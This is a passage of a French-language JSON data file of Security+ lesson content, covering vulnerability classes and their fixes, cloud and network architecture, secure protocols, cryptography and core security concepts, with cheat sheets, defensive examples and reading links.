        "heading": "Se défendre contre le malware en couches"
      }
    ],
    "overview": [
      "Le malware n'est pas une seule chose : un ver qui se propage lui-même, un cheval de Troie que l'utilisateur installe volontiers et du code sans fichier vivant seulement en mémoire exigent des défenses complètement différentes. Security+ attend que vous les distinguiez et sachiez ce que chacun implique pour la détection et la réponse.",
      "Cette leçon couvre les grands types de malware — ransomware (y compris la double extorsion), chevaux de Troie et RAT, vers contre virus, malware sans fichier, rootkits et bootkits, spyware, bombes logiques, portes dérobées — plus les techniques d'évasion (packers, polymorphisme, process hollowing) qui les rendent difficiles à attraper."
    ]
  },
  "cy-vulns": {
    "cheatSheet": [
      [
        "Zero-day",
        "Exploité avant que le fournisseur sache/corrige"
      ],
      [
        "Dépassement de tampon",
        "Écrire au-delà des limites ; correction : langages sûrs, ASLR, DEP"
      ],
      [
        "Condition de course",
        "Écart entre contrôle et usage (TOCTOU)"
      ],
      [
        "Correction SQLi",
        "Requêtes paramétrées"
      ],
      [
        "Correction XSS",
        "Encodage de sortie + CSP"
      ],
      [
        "XSS stocké / réfléchi / DOM",
        "Persiste / rebondit / JS côté client"
      ],
      [
        "Correction CSRF",
        "Jetons anti-CSRF, cookies SameSite"
      ],
      [
        "Correction rejeu",
        "Nonces et horodatages"
      ],
      [
        "Liste d'autorisation > liste de refus",
        "Les listes de refus manquent le prochain contournement"
      ],
      [
        "Moindre privilège",
        "Seulement l'accès nécessaire"
      ],
      [
        "Défense en profondeur",
        "En couches ; aucun point unique de défaillance"
      ]
    ],
    "examples": [
      {
        "code": "CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H   = 9,8 Critique\n\nAV:N  attaque via le réseau\nAC:L  aucune condition spéciale\nPR:N  aucun compte requis\nUI:N  aucune interaction utilisateur\nC/I/A:H  compromission complète",
        "explanation": "Le vecteur vous dit pourquoi c'est critique : un attaquant réseau non authentifié obtient le contrôle complet. CVSS v4.0 est désormais publié ; lisez ses vecteurs de la même façon, avec des métriques supplémentaires en plus.",
        "title": "Lire un vecteur CVSS v3.1"
      }
    ],
    "further_reading": [
      {
        "title": "National Vulnerability Database",
        "url": "https://nvd.nist.gov/"
      },
      {
        "title": "Programme CVE",
        "url": "https://www.cve.org/"
      },
      {
        "title": "FIRST — Common Vulnerability Scoring System",
        "url": "https://www.first.org/cvss/"
      }
    ],
    "learn": [
      {
        "body": [
          "Un zero-day est exploité avant que le fournisseur le connaisse ou le corrige : la réponse est donc l'isolation et la surveillance plutôt que la correction. Les dépassements de tampon écrivent au-delà des limites d'un tampon pour détourner l'exécution, atténués par les langages sûrs, ASLR (qui randomise la disposition mémoire) et DEP/NX. Les conditions de course (time-of-check to time-of-use) exploitent l'écart entre un contrôle de sécurité et l'action qu'il a approuvée.",
          "Les failles d'injection partagent une cause racine : une entrée non fiable traitée comme du code. L'injection SQL manipule les bases de données (correction : requêtes paramétrées), le cross-site scripting injecte des scripts dans les navigateurs des victimes (correction : encodage de sortie plus Content Security Policy), et la famille s'étend à l'injection LDAP, à l'injection de template et à XXE, où les parseurs XML résolvent des entités externes pour lire des fichiers. Le cross-site request forgery trompe un navigateur connecté pour des actions non voulues, contré par les jetons anti-CSRF.",
          "Les attaques par rejeu renvoient des données valides capturées, battues par les nonces et les horodatages. Les attaques par rétrogradation forcent une crypto plus faible, contrées par HSTS et l'imposition de version. Les attaques par canal auxiliaire extraient des secrets du timing ou du comportement du cache — la classe Spectre — atténuées par du code à temps constant."
        ],
        "heading": "Classes de failles à reconnaître"
      },
      {
        "body": [
          "Validez l'entrée contre une liste d'autorisation de valeurs connues bonnes ; les listes de refus manquent toujours le prochain contournement. Encodez la sortie pour son contexte afin que les données ne puissent jamais s'exécuter. Séparez le code des données avec des requêtes paramétrées. Aucune de ces mesures n'est optionnelle — ce sont les vraies corrections, pas des suggestions.",
          "Le moindre privilège n'accorde que l'accès dont une tâche a besoin, limitant le rayon d'impact de toute compromission. La défense en profondeur empile les contrôles pour qu'aucun échec unique ne soit fatal. La réduction de surface d'attaque retire ce que les attaquants pourraient cibler en premier lieu. Et la « sécurité par l'obscurité » — cacher les détails — échoue dès qu'elle est découverte : ne l'utilisez donc que comme une couche parmi beaucoup, selon le principe de Kerckhoffs."
        ],
        "heading": "Les atténuations qui marchent"
      },
      {
        "body": [
          "Différentes techniques trouvent différentes failles. L'analyse statique (SAST) lit le code source à la recherche de motifs comme une entrée non assainie atteignant une requête. Les tests dynamiques (DAST) attaquent l'application en marche depuis l'extérieur. L'analyse de composition logicielle vérifie les bibliothèques tierces contre les CVE connus, ce qui compte parce que la plupart du code applicatif aujourd'hui est constitué de dépendances open source. Le fuzzing nourrit des entrées malformées pour trouver des plantages qui signalent souvent des bugs de sûreté mémoire.",
          "Aucune ne remplace la revue de conception. La modélisation des menaces, par exemple avec STRIDE, demande ce qui pourrait mal tourner avant que le code existe et attrape des classes entières de problèmes, comme un contrôle d'autorisation manquant sur une API, que les scanners peinent à voir. Utilisez les contrôles automatisés bon marché à chaque commit et réservez la revue manuelle et les tests d'intrusion aux composants à plus haut risque."
        ],
        "heading": "Trouver les vulnérabilités avant les attaquants"
      }
    ],
    "overview": [
      "Les vulnérabilités sont la matière première de toute attaque, et Security+ teste si vous savez nommer la classe de faille, expliquer comment elle est exploitée et énoncer la correction. Mémoriser des CVE individuels ne sert à rien ; reconnaître qu'une entrée non assainie plus du SQL construit par chaînes égale injection, c'est la compétence.",
      "Cette leçon couvre les grandes classes de vulnérabilités — zero-days, dépassements de tampon, conditions de course, failles d'injection (SQL, XSS, CSRF, XXE, LDAP, template), faiblesses cryptographiques et de protocole — et les atténuations qui marchent vraiment : validation d'entrée, requêtes paramétrées, encodage de sortie, moindre privilège et défense en profondeur."
    ]
  },
  "cy-cloud-arch": {
    "cheatSheet": [
      [
        "IaaS / PaaS / SaaS",
        "Vous gérez l'OS / le code / données+accès"
      ],
      [
        "Cause n° 1 de compromission cloud",
        "Mauvaise configuration du client"
      ],
      [
        "CSPM",
        "Analyse continue des mauvaises configurations"
      ],
      [
        "Hyperviseur type 1 / 2",
        "Métal nu / sur l'OS hôte"
      ],
      [
        "Évasion de VM",
        "L'invité s'échappe vers l'hyperviseur"
      ],
      [
        "Risque conteneur",
        "Noyau partagé ; exécuter en non-root"
      ],
      [
        "Image dorée",
        "Modèle approuvé et durci"
      ],
      [
        "Infrastructure immuable",
        "Remplacer, ne pas corriger"
      ],
      [
        "Règle des secrets",
        "Injecter à l'exécution, jamais intégrer"
      ],
      [
        "Confiance zéro",
        "Ne jamais faire confiance, toujours vérifier"
      ]
    ],
    "examples": [
      {
        "code": "Charge de travail : application web sur VM IaaS\nFournisseur : centre de données physique, hôtes, hyperviseur, tissu réseau\nClient :      correctifs de l'OS invité, règles de pare-feu, IAM, code applicatif, données, clés de chiffrement\n\nMême application sur un service PaaS managé :\nLe fournisseur ajoute : correctifs de l'OS et du runtime\nLe client garde : IAM, code applicatif, données, configuration",
        "explanation": "Monter dans la pile confie davantage de couches au fournisseur, mais l'identité, les données et la configuration restent toujours chez le client ; c'est là qu'ont lieu la plupart des compromissions cloud.",
        "title": "Responsabilité partagée pour une charge de travail"
      }
    ],
    "further_reading": [
      {
        "title": "AWS Well-Architected Framework",
        "url": "https://docs.aws.amazon.com/wellarchitected/latest/userguide/"
      },
      {
        "title": "Microsoft Cloud Adoption Framework",
        "url": "https://learn.microsoft.com/en-us/azure/cloud-adoption-framework/"
      },
      {
        "title": "Google Cloud Architecture Framework",
        "url": "https://cloud.google.com/architecture/framework"
      }
    ],
    "learn": [
      {
        "body": [
          "L'IaaS loue de l'infrastructure brute (vous gérez l'OS et au-dessus), le PaaS loue une plateforme (vous gérez le code et les données), le SaaS loue un logiciel fini (vous gérez les utilisateurs, les accès et les données). Plus on monte dans la pile, moins on contrôle — et plus le fournisseur sécurise. Les clouds publics sont multilocataires et partagés, les clouds privés sont dédiés, l'hybride mélange les deux, et les clouds communautaires servent des organisations paires.",
          "Les mauvaises configurations — buckets de stockage publics, groupes de sécurité ouverts, clés exposées — causent plus de compromissions que les zero-days. La gestion de la posture de sécurité cloud (CSPM) les recherche en continu. Les migrations « lift-and-shift » déplacent les charges de travail sans les modifier, ce qui est rapide mais emporte les faiblesses du sur-site dans le cloud."
        ],
        "heading": "Modèles et ligne de partage"
      },
      {
        "body": [
          "Les hyperviseurs de type 1 tournent sur le métal nu, tandis que ceux de type 2 tournent au-dessus d'un OS hôte. La prolifération de VM — des machines virtuelles non suivies et non corrigées — est un échec de gestion d'actifs, et l'évasion de VM (l'invité qui s'échappe vers l'hyperviseur) est rare mais catastrophique. Les conteneurs partagent le noyau de l'hôte, donc un bug du noyau fait échapper tous les conteneurs de l'hôte : exécutez-les en non-root, gardez des images minimales et analysez-les en CI.",
          "Durcissez avec des images dorées (modèles approuvés), une infrastructure immuable (remplacer plutôt que corriger), l'analyse de l'infrastructure en code et des secrets injectés à l'exécution — jamais intégrés aux images. La confiance zéro (« ne jamais faire confiance, toujours vérifier ») remplace le réseau plat de l'ère VPN par un accès par requête, conscient de l'identité ; la microsegmentation et les maillages de services (TLS mutuel entre services) en sont l'expression réseau."
        ],
        "heading": "Virtualisation, conteneurs et confiance zéro"
      },
      {
        "body": [
          "La plupart des compromissions cloud viennent de la configuration, pas d'attaques contre le fournisseur. Les erreurs récurrentes sont les buckets ou blobs de stockage laissés publics, des permissions IAM trop larges comme des actions génériques (wildcard) ou des rôles d'administration inutilisés, des clés d'accès à longue durée de vie commitées dans le code, des groupes de sécurité ouverts à 0.0.0.0/0 sur les ports de gestion, et une journalisation jamais activée, de sorte qu'il n'existe aucune trace quand quelque chose tourne mal.",
          "Les corrections relèvent surtout de garde-fous plutôt que d'héroïsme : bloquer l'accès public au niveau du compte, imposer le moindre privilège avec des politiques revues par des outils comme IAM Access Analyzer, utiliser des rôles et des identifiants à courte durée de vie plutôt que des clés, analyser l'infrastructure en code avant le déploiement, et exécuter des contrôles de posture en continu (CSPM) qui alertent quand une ressource dérive de la référence."
        ],
        "heading": "Mauvaises configurations cloud fréquentes"
      }
    ],
    "overview": [
      "La sécurité du cloud commence par une vérité inconfortable : la plupart des compromissions cloud viennent d'une mauvaise configuration du client, pas d'une défaillance du fournisseur. Le modèle de responsabilité partagée trace la limite, et Security+ attend que vous la traciez différemment pour l'IaaS, le PaaS et le SaaS.",
      "Cette leçon couvre les modèles de service et de déploiement cloud, la sécurité de la virtualisation et des conteneurs, et la direction « confiance zéro » (zero trust) que prend l'architecture moderne — plus les contrôles pratiques (CSPM, images dorées, gestion des secrets) qui protègent les parcs cloud."
    ]
  },
  "cy-net-arch": {
    "cheatSheet": [
      [
        "DMZ",
        "Réseau tampon ; pare-feu des deux côtés"
      ],
      [
        "Jamais en DMZ",
        "Les bases de données"
      ],
      [
        "But de la segmentation",
        "Limiter le mouvement latéral"
      ],
      [
        "Hôte bastion",
        "Entrée admin unique et durcie"
      ],
      [
        "Pot de miel",
        "Leurre ; tout contact = alerte"
      ],
      [
        "Jeton de miel",
        "Faux identifiant servant de piège"
      ],
      [
        "Coupure physique",
        "Aucun chemin réseau du tout"
      ],
      [
        "Diode de données",
        "Flux à sens unique dans le matériel"
      ],
      [
        "WAF",
        "Filtre les attaques HTTP"
      ],
      [
        "IDS contre IPS",
        "Alerter seulement contre bloquer en ligne"
      ]
    ],
    "examples": [
      {
        "code": "Zone      Entrant autorisé depuis      Ports\n--------  ---------------------------  ---------\nDMZ/web   Internet                     443\nApp       Niveau web uniquement        8443\nBD        Niveau app uniquement        5432\nGestion   Hôte de rebond admin seul    22, 3389\nDéfaut    tout refuser, journaliser les refus",
        "explanation": "Chaque niveau ne parle qu'à son voisin, de sorte qu'un serveur web compromis ne peut pas joindre la base de données directement. Le refus par défaut et la journalisation rendent le mouvement latéral visible.",
        "title": "Règles de segmentation à trois niveaux"
      }
    ],
    "further_reading": [
      {
        "title": "NIST SP 800-41 Rev. 1 : lignes directrices sur les pare-feu et leur politique",
        "url": "https://csrc.nist.gov/pubs/sp/800/41/r1/final"
      },
      {
        "title": "Modèle de maturité confiance zéro de la CISA",
        "url": "https://www.cisa.gov/zero-trust-maturity-model"
      },
      {
        "title": "NIST SP 800-207 : architecture confiance zéro",
        "url": "https://csrc.nist.gov/pubs/sp/800/207/final"
      }
    ],
    "learn": [
      {
        "body": [
          "Une DMZ (sous-réseau filtré) est un réseau tampon entre Internet et le LAN interne, protégé par un pare-feu des deux côtés. Les serveurs web, les relais de messagerie et les concentrateurs VPN y ont leur place ; les bases de données jamais — si un hôte de la DMZ tombe, les données restent à l'intérieur.",
          "La segmentation limite le mouvement latéral et le rayon d'impact : un portable compromis ne devrait jamais atteindre la technologie opérationnelle. Les VLAN séparent au niveau de la couche 2 (attention au saut de VLAN par double étiquetage) tandis que les sous-réseaux séparent à la couche 3, et la microsegmentation descend la politique jusqu'aux charges de travail individuelles. Un hôte de rebond (bastion) est le point d'entrée unique et durci pour l'administration — protégez-le par MFA, journalisez tout, et ne faites jamais de RDP vers les serveurs directement depuis les VLAN utilisateurs."
        ],
        "heading": "Zones et segmentation"
      },
      {
        "body": [
          "Les pots de miel sont des systèmes leurres qui alertent dès qu'on les touche — aucun utilisateur légitime ne le ferait, donc le signal est presque pur. Les réseaux de miel étendent l'idée à de faux réseaux entiers, et les jetons de miel sont de faux identifiants ou fichiers (une fausse clé AWS dans le code) qui déclenchent une alerte immédiate. Les coupures physiques isolent sans aucun chemin réseau (même si les clés USB et les initiés les franchissent), tandis que les diodes de données imposent un flux à sens unique dans le matériel.",
          "Les pare-feu à état suivent les connexions plutôt que de juger les paquets isolément, et les politiques de zones refusent par défaut entre zones de confiance. Un WAF filtre les attaques au niveau HTTP devant les applications web, un IDS ne fait qu'alerter tandis qu'un IPS bloque en ligne (réglez d'abord en mode IDS pour éviter les pannes par faux positifs), et les proxys inverses terminent les connexions des clients pour que les serveurs d'origine restent cachés."
        ],
        "heading": "Déception, isolation et application"
      },
      {
        "body": [
          "Un schéma de segmentation est une affirmation ; les tests en font une preuve. Depuis un hôte de chaque zone, essayez de joindre les services que la conception dit devoir être bloqués, par exemple le port de la base de données depuis le VLAN utilisateurs, et confirmez que la connexion échoue et que le pare-feu journalise le refus. Des outils comme nmap depuis l'intérieur de chaque segment, ou la simulation automatisée de brèche et d'attaque, rendent cela répétable.",
          "Retestez après les changements. Les règles s'accumulent avec le temps : un « any-any » temporaire ajouté pour une migration, un groupe d'objets trop large, une route VPN oubliée. Une revue régulière des règles qui retire celles inutilisées ou masquées, combinée à un contrôle des changements exigeant un responsable métier pour chaque règle, conserve la segmentation que la conception prévoyait."
        ],
        "heading": "Vérifier que la segmentation fonctionne"
      }
    ],
    "overview": [
      "L'architecture réseau est l'endroit où la politique de sécurité devient une géographie : ce qui se trouve dans la DMZ, quels VLAN peuvent se joindre, et où se situe le point d'entrée unique et gardé. Si la topologie est juste, la plupart des attaques tombent à court de route.",
      "Cette leçon couvre les DMZ, la segmentation (VLAN, microsegmentation), les hôtes bastions, la déception (pots de miel, réseaux de miel, jetons de miel), les coupures physiques (air gaps) et les diodes de données, ainsi que les concepts de pare-feu et d'IDS/IPS qui font respecter l'ensemble."
    ]
  },
  "cy-secure-proto": {
    "cheatSheet": [
      [
        "TLS 1.3",
        "Plus rapide, chiffrements faibles abandonnés"
      ],
      [
        "HSTS",
        "Force HTTPS, bloque la rétrogradation"
      ],
      [
        "S/MIME",
        "Chiffrement + signature des e-mails"
      ],
      [
        "SFTP contre FTPS",
        "Sur SSH:22 contre FTP sur TLS"
      ],
      [
        "SNMPv3",
        "Ajoute authentification + chiffrement"
      ],
      [
        "Tunnel / ESP IPSec",
        "Paquet entier / chiffrer+authentifier"
      ],
      [
        "Tunnel divisé contre complet",
        "Entreprise seule contre tout le trafic via VPN"
      ],
      [
        "SAE WPA3",
        "Résiste aux dictionnaires hors ligne"
      ],
      [
        "Enterprise contre Personal",
        "802.1X par utilisateur contre PSK partagée"
      ],
      [
        "Jumeau maléfique",
        "Faux AP clonant un vrai SSID"
      ],
      [
        "Atténuation désauthentification",
        "Trames de gestion protégées 802.11w"
      ]
    ],
    "examples": [
      {
        "code": "Non sécurisé  Port   Remplacer par       Port\n------------  -----  ------------------  -----\nTelnet        23     SSH                 22\nFTP           21     SFTP / FTPS         22 / 990\nHTTP          80     HTTPS (TLS 1.2+)    443\nLDAP          389    LDAPS               636\nSNMPv1/2c     161    SNMPv3 (authPriv)   161\nPOP3/IMAP     110/143 POP3S/IMAPS        995/993",
        "explanation": "Les protocoles hérités envoient les identifiants en clair. Leurs versions sécurisées ajoutent chiffrement et authentification, habituellement sur un autre port.",
        "title": "Remplacements de protocoles non sécurisés"
      }
    ],
    "further_reading": [
      {
        "title": "RFC 8446 : le protocole Transport Layer Security (TLS) version 1.3",
        "url": "https://www.rfc-editor.org/info/rfc8446/"
      },
      {
        "title": "RFC 4301 : architecture de sécurité pour le protocole Internet",
        "url": "https://www.rfc-editor.org/info/rfc4301/"
      },
      {
        "title": "Mozilla — TLS côté serveur",
        "url": "https://wiki.mozilla.org/Security/Server_Side_TLS"
      }
    ],
    "learn": [
      {
        "body": [
          "TLS fournit la confidentialité, l'intégrité et l'authentification du serveur ; la version 1.3 est plus rapide, abandonne les chiffrements faibles et chiffre davantage de la poignée de main — désactivez SSL et tout ce qui est inférieur à 1.2. Les autorités de certification se portent garantes des clés publiques, les en-têtes HSTS forcent les navigateurs sur HTTPS (déjouant les attaques par rétrogradation), et l'épinglage de certificat fait qu'une application ne fait confiance qu'à des certificats précis, quel que soit le magasin d'autorités.",
          "SSH remplace Telnet en clair pour tout, SFTP (sur SSH) vaut mieux que FTPS (FTP sur TLS) pour le transfert de fichiers, SNMPv3 ajoute l'authentification et le chiffrement qui manquent aux chaînes de communauté de v1/v2c, LDAPS chiffre les requêtes d'annuaire, et DNSSEC valide les réponses DNS contre l'empoisonnement de cache. Le mode ESP d'IPSec (chiffrer plus authentifier) en mode tunnel est la construction standard du VPN site à site."
        ],
        "heading": "TLS, certificats et services sécurisés"
      },
      {
        "body": [
          "Les VPN à tunnel divisé n'envoient que le trafic d'entreprise dans le tunnel (plus rapide), tandis que le tunnel complet envoie tout (inspectable et contrôlé). Les VPN site à site relient des réseaux ; les VPN d'accès distant relient des utilisateurs nomades. Le VPN toujours actif se connecte avant l'ouverture de session de l'utilisateur, de sorte que la politique et les correctifs s'appliquent hors réseau.",
          "WPA3 remplace les poignées de main cassables de WPA2 par SAE, qui résiste aux attaques par dictionnaire hors ligne ; WPA2-Enterprise ajoute une authentification 802.1X par utilisateur via RADIUS au lieu d'une seule PSK partagée. Les points d'accès pirates et les jumeaux maléfiques (evil twins, de faux AP clonant un vrai SSID) sont contrés par la prévention d'intrusion sans-fil et le NAC côté filaire. Les attaques de désauthentification usurpent des trames de déconnexion pour capturer des poignées de main — les trames de gestion protégées 802.11w les atténuent. Bluetooth et NFC apportent des risques à courte portée (interception d'appairage, attaques par relais) ; gardez le mode découvrable éteint."
        ],
        "heading": "Architectures VPN et sans-fil"
      },
      {
        "body": [
          "Un bon choix de protocole se laisse facilement saper par des réglages faibles, alors testez ce qu'un serveur offre réellement. `openssl s_client -connect host:443 -tls1_1` devrait échouer sur un serveur moderne, et des outils comme testssl.sh ou le test Qualys SSL Labs listent les versions de protocole prises en charge, les suites de chiffrement, les problèmes de chaîne de certificats et l'absence de HSTS.",
          "Une référence saine aujourd'hui : TLS 1.2 et 1.3 uniquement, échange de clés à secret persistant (ECDHE), chiffrements AEAD comme AES-GCM ou ChaCha20-Poly1305, une chaîne de certificats complète, des certificats renouvelés automatiquement avant expiration, et HSTS sur les services web. Désactivez les anciens protocoles comme SSL 3.0, TLS 1.0 et 1.1 partout, y compris sur les services internes faciles à oublier."
        ],
        "heading": "Vérifier une configuration TLS"
      }
    ],
    "overview": [
      "Les protocoles sont des promesses sur la façon dont les données circulent, et les versions sécurisées des protocoles familiers sont là où vit l'essentiel de la sécurité quotidienne : le S qui transforme HTTP en HTTPS, le 3 qui transforme SNMPv2c en SNMPv3, le tunnel qui transforme l'accès distant d'une exposition en non-événement.",
      "Cette leçon couvre TLS et les certificats, les protocoles sécurisés de gestion et de transfert de fichiers, IPSec, les architectures VPN et la sécurité sans-fil, de WPA3 jusqu'au Bluetooth — les connaissances sur les protocoles que Security+ teste directement."
    ]
  },
  "cy-crypto": {
    "cheatSheet": [
      [
        "Diffie-Hellman",
        "Convenir d'un secret sur un canal public"
      ],
      [
        "Enveloppe numérique",
        "Clé de message symétrique, chiffrée asymétriquement"
      ],
      [
        "DV / OV / EV",
        "Validation domaine / organisation / étendue"
      ],
      [
        "Générique contre SAN",
        "Sous-domaines *.domaine contre plusieurs noms différents"
      ],
      [
        "Auto-signé",
        "Chiffre très bien ; aucune garantie de confiance"
      ],
      [
        "Séquestre de clés",
        "Un tiers détient des copies pour la récupération"
      ],
      [
        "HSM contre TPM",
        "Coffre réseau contre puce de carte mère"
      ],
      [
        "AES-GCM",
        "Chiffrement authentifié : confidentialité + intégrité"
      ],
      [
        "Étapes de signature",
        "Hacher, puis chiffrer l'empreinte avec la clé privée"
      ],
      [
        "Validation de chaîne",
        "Feuille → intermédiaire → racine de confiance"
      ],
      [
        "Épinglage",
        "L'application n'accepte qu'une seule clé précise"
      ],
      [
        "ECC P-256",
        "≈ force RSA-3072, bien moins de calcul"
      ]
    ],
    "examples": [
      {
        "code": "$ echo -n 'hello' | sha256sum\n2cf24dba5fb0a30e26e83b2ac5b9e29e1b161e5c1fa7425e73043362938b9824   (sens unique)\n\n$ openssl enc -aes-256-gcm ...          # réversible avec la clé (confidentialité)\n$ openssl dgst -sha256 -sign key.pem file  # la clé privée signe, la clé publique vérifie (intégrité + origine)",
        "explanation": "Le hachage prouve que le contenu n'a pas changé, le chiffrement le cache, et une signature prouve qui l'a produit. Les mots de passe sont stockés avec des empreintes lentes et salées (Argon2id, bcrypt), jamais chiffrés.",
        "title": "Hachage contre chiffrement contre signature"
      }
    ],
    "further_reading": [
      {
        "title": "NIST SP 800-175B Rev. 1 : ligne directrice sur l'utilisation des normes cryptographiques",
        "url": "https://csrc.nist.gov/pubs/sp/800/175/b/r1/final"
      },
      {
        "title": "RFC 5280 : infrastructure à clés publiques Internet X.509, profil de certificat et de CRL",
        "url": "https://www.rfc-editor.org/info/rfc5280/"
      },
      {
        "title": "OWASP — aide-mémoire sur le stockage cryptographique",
        "url": "https://cheatsheetseries.owasp.org/cheatsheets/Cryptographic_Storage_Cheat_Sheet.html"
      }
    ],
    "learn": [
      {
        "body": [
          "Deux parties qui ne se sont jamais rencontrées peuvent quand même convenir d'un secret sur un canal public grâce à Diffie-Hellman : chacune combine une valeur privée avec la valeur publique de l'autre, et toutes deux arrivent au même secret tandis que les écouteurs ne le peuvent pas. Cela résout la distribution de clés sans jamais transmettre la clé elle-même.",
          "Les systèmes réels utilisent rarement un seul type de chiffrement. Une enveloppe numérique chiffre le message avec une clé symétrique rapide, puis chiffre cette clé avec la clé publique du destinataire — la vitesse symétrique pour les données en masse, la commodité asymétrique pour la clé. Les poignées de main TLS fonctionnent de la même façon, et des clés éphémères par session donnent le secret persistant parfait.",
          "Les chiffrements par bloc comme AES chiffrent des morceaux de taille fixe ; les chiffrements par flot chiffrent bit à bit. Préférez les modes authentifiés comme AES-GCM, qui regroupent confidentialité et intégrité, au CBC simple, qui exige un HMAC séparé pour détecter les altérations. Et rappelez-vous la division fondamentale : le hachage est à sens unique sans clé, le chiffrement est réversible avec une clé."
        ],
        "heading": "Convenir de secrets et mélanger les chiffrements"
      },
      {
        "body": [
          "Un certificat lie une clé publique à une identité, garantie par une autorité de certification. Les certificats à validation de domaine (DV) ne prouvent que le contrôle du domaine ; ceux à validation d'organisation (OV) vérifient l'entreprise ; ceux à validation étendue (EV) examinent rigoureusement. Les trois chiffrent à l'identique — la différence est la quantité d'identité vérifiée.",
          "Choisissez les caractères génériques (*.example.com) pour de nombreux sous-domaines d'un même domaine, et les certificats SAN quand un certificat doit couvrir plusieurs noms différents. Les certificats auto-signés chiffrent très bien, mais aucun tiers de confiance ne s'en porte garant, donc les navigateurs avertissent — acceptable dans un labo, pas en production.",
          "La confiance descend une chaîne : la feuille a été signée par un intermédiaire, signé par une racine en laquelle votre système a confiance. Les intermédiaires existent pour que la clé racine puisse rester hors ligne ; si un intermédiaire est compromis, il peut être révoqué sans remplacer la racine. L'épinglage de certificat va plus loin — une application n'accepte qu'une seule clé précise — déjouant les attaques par autorité malveillante au prix de rotations pénibles."
        ],
        "heading": "Certificats et la PKI qui les soutient"
      },
      {
        "body": [
          "Une signature numérique est une empreinte du message chiffrée avec la clé privée de l'expéditeur. La vérification déchiffre avec la clé publique, rehache et compare. Elle prouve l'origine et l'intégrité — mais pas la confidentialité, puisque quiconque peut lire un message signé.",
          "Les clés ont besoin de domiciles et de cycles de vie. Un module de sécurité matériel (HSM) est un coffre relié au réseau qui sert des clés à de nombreux systèmes ; un TPM est une puce qui lie les clés à une seule carte mère. Faites tourner les clés selon un calendrier et immédiatement en cas de compromission soupçonnée, et ne les codez jamais en dur dans un logiciel livré — quiconque télécharge l'application possède la clé.",
          "La cryptographie sur courbes elliptiques donne plus de force par bit que RSA : une courbe de 256 bits rivalise avec RSA-3072, raison pour laquelle ECC domine sur les téléphones et les appareils contraints. Et quand le secret doit aussi cacher l'existence même du message, la stéganographie glisse des données dans des fichiers innocents — mais, contrairement au chiffrement, elle ne fournit aucune garantie mathématique une fois découverte."
        ],
        "heading": "Clés, signatures et où elles vivent"
      }
    ],
    "overview": [
      "La cryptographie est la machinerie silencieuse sous presque chaque contrôle de sécurité : le TLS qui protège une connexion, l'empreinte qui prouve qu'un fichier est intact, la signature qui rend une mise à jour logicielle digne de confiance. Security+ attend que vous connaissiez non seulement les noms, mais aussi quand chaque outil convient.",
      "Cette leçon couvre la façon dont des inconnus conviennent de secrets (échange de clés), comment le chiffrement hybride obtient le meilleur des deux mondes, ce que les certificats prouvent réellement, et comment les pièces — chiffrements, empreintes, signatures — se combinent en systèmes fonctionnels."
    ]
  },
  "cy-concepts": {
    "cheatSheet": [
      [
        "Rançongiciel chiffrant des fichiers",
        "Disponibilité (+ confidentialité si volés)"
      ],
      [
        "Soldes erronés, aucune panne",
        "Intégrité"
      ],
      [
        "DDoS sur la boutique web",
        "Disponibilité"
      ],
      [
        "Identifiants HTTP reniflés",
        "Confidentialité"
      ],
      [
        "AAA",
        "Authentifier, autoriser, journaliser"
      ],
      [
        "Refus implicite",
        "Refuser sauf autorisation explicite"
      ],
      [
        "Confiance zéro",
        "Ne jamais faire confiance, toujours vérifier, en continu"
      ],
      [
        "Microsegmentation",
        "Minuscules zones isolées limitant le mouvement latéral"
      ],
      [
        "Bornes / sas / Faraday",
        "Anti-bélier / anti-talonnage / anti-radio"
      ],
      [
        "FAR contre FRR",
        "Admettre à tort contre refuser à tort ; le CER compare"
      ],
      [
        "Piège biométrique",
        "Impossible de révoquer une empreinte"
      ],
      [
        "Séparation des tâches",
        "Aucune personne seule n'accomplit la fraude"
      ],
      [
        "Congés obligatoires",
        "La fraude exigeant une couverture s'effondre"
      ]
    ],
    "examples": [
      {
        "code": "Actif : base de données clients\nPolitique  classification des données, revues d'accès\nPhysique   centre de données contrôlé par badge\nPérimètre  pare-feu, WAF\nRéseau     BD en sous-réseau isolé\nHôte       OS durci, EDR\nAppli      requêtes paramétrées, utilisateur BD au moindre privilège\nDonnées    chiffrement au repos, masquage de colonnes",
        "explanation": "Aucune couche seule n'est parfaite ; un attaquant qui contourne le WAF rencontre encore le moindre privilège et le chiffrement.",
        "title": "Défense en profondeur autour d'un actif"
      }
    ],
    "further_reading": [
      {
        "title": "Référentiel de cybersécurité du NIST",
        "url": "https://www.nist.gov/cyberframework"
      },
      {
        "title": "Certification CompTIA Security+",
        "url": "https://www.comptia.org/en-us/certifications/security/"
      },
      {
        "title": "ISO/IEC 27001 — management de la sécurité de l'information",
        "url": "https://www.iso.org/standard/27001"
      }
    ],
    "learn": [
      {
        "body": [
          "La confidentialité garde les secrets secrets, l'intégrité garde les données dignes de confiance, la disponibilité garde les systèmes joignables. Un rançongiciel qui chiffre vos fichiers attaque la disponibilité ; quand il les vole aussi pour une double extorsion, la confidentialité tombe également. Une base de données aux soldes erronés sans panne est un échec d'intégrité — et seule une copie propre vérifiée la restaure, pas n'importe quelle sauvegarde.",
          "La redondance — RAID, grappes, générateurs — achète la disponibilité. Les empreintes, sommes de contrôle et le contrôle de version achètent l'intégrité en détectant les changements. Le chiffrement achète la confidentialité. La plupart des contrôles réels servent principalement un objectif ; savoir lequel vous dit ce qu'une attaque donnée brise réellement.",
          "AAA sépare trois questions : l'authentification (prouver qui vous êtes), l'autorisation (ce que vous pouvez faire) et la journalisation (une trace de ce que vous avez fait). Un badge qui ouvre la porte sans rien journaliser a échoué à la journalisation — et sans cette trace, la réponse aux incidents est aveugle. L'autorisation devrait refuser implicitement par défaut : rien n'est permis sauf octroi explicite."
        ],
        "heading": "CIA et AAA en pratique"
      },
      {
        "body": [
          "L'ancien modèle du château et des douves faisait confiance à tout ce qui était dans le réseau. La confiance zéro ne suppose aucune confiance implicite selon l'emplacement : chaque requête est vérifiée en continu, selon l'identité, la santé de l'appareil et le contexte. Un portable compromis sur le LAN ne bénéficie d'aucun passe-droit.",
          "La microsegmentation découpe le réseau en minuscules zones isolées, de sorte qu'en percer une n'ouvre pas le reste. La validation continue revérifie tout au long de la session plutôt qu'une seule fois à la connexion. Le moteur de politique décide, l'administrateur configure et le point d'application applique — les trois pièces logiques d'une architecture NIST 800-207.",
